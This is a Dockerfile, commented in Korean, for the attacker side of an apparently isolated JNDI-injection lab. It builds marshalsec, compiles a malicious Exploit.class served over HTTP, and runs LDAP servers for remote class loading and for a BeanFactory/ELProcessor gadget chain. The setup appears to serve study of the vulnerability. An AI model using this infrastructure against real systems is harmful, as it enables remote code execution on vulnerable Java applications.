# ============================================================
# attacker : 두 종류의 LDAP 서버 + HTTP 클래스 서버
#
#  [포트 1389] marshalsec LDAP referral → 원격 클래스 로딩 (조건①)
#  [포트 1390] Gadget LDAP → BeanFactory+ELProcessor 로컬 가젯 (조건③)
#  [포트 8888] HTTP class server → Exploit.class 제공
#
# labnet(internal) 내부에서 victim 의 JNDI 질의를 수신
# ============================================================

# ---- build stage : marshalsec 소스 빌드 ----
FROM maven:3.8-eclipse-temurin-11 AS build
WORKDIR /build
RUN apt-get update && apt-get install -y --no-install-recommends git \
    && rm -rf /var/lib/apt/lists/*
RUN git clone https://github.com/mbechler/marshalsec.git . \
    && mvn -q clean package -DskipTests

# ---- runtime stage ----
FROM eclipse-temurin:11-jdk-jammy
WORKDIR /attacker

# HTTP 서버용 python3 + 공격 트리거용 curl
RUN apt-get update && apt-get install -y --no-install-recommends python3 curl \
    && rm -rf /var/lib/apt/lists/*

# marshalsec 올인원 jar (UnboundID SDK 포함)
COPY --from=build /build/target/marshalsec-*-all.jar /attacker/marshalsec.jar

# 악성 클래스 : bytecode target 8 → JDK8/JDK11 victim 모두 로딩 가능
COPY Exploit.java /attacker/
RUN javac --release 8 Exploit.java

# 로컬 가젯 체인 LDAP 서버 v2 (직렬화된 ResourceRef 사용)
# tomcat-embed-core 필요: ResourceRef 클래스 (BeanFactory instanceof 체크)
RUN curl -sL -o /attacker/tomcat-embed-core-9.0.46.jar \
    https://repo1.maven.org/maven2/org/apache/tomcat/embed/tomcat-embed-core/9.0.46/tomcat-embed-core-9.0.46.jar

COPY GadgetLDAPServer.java /attacker/
RUN javac -cp marshalsec.jar:tomcat-embed-core-9.0.46.jar GadgetLDAPServer.java

# 스크립트 복사 & 실행 권한
COPY entrypoint.sh attack.sh attack-gadget.sh /attacker/
RUN sed -i 's/\r$//' /attacker/entrypoint.sh /attacker/attack.sh \
        /attacker/attack-gadget.sh \
    && chmod +x /attacker/entrypoint.sh /attacker/attack.sh \
        /attacker/attack-gadget.sh

# 1389: marshalsec LDAP,  1390: Gadget LDAP,  8888: HTTP class server
EXPOSE 1389 1390 8888
ENTRYPOINT ["/attacker/entrypoint.sh"]
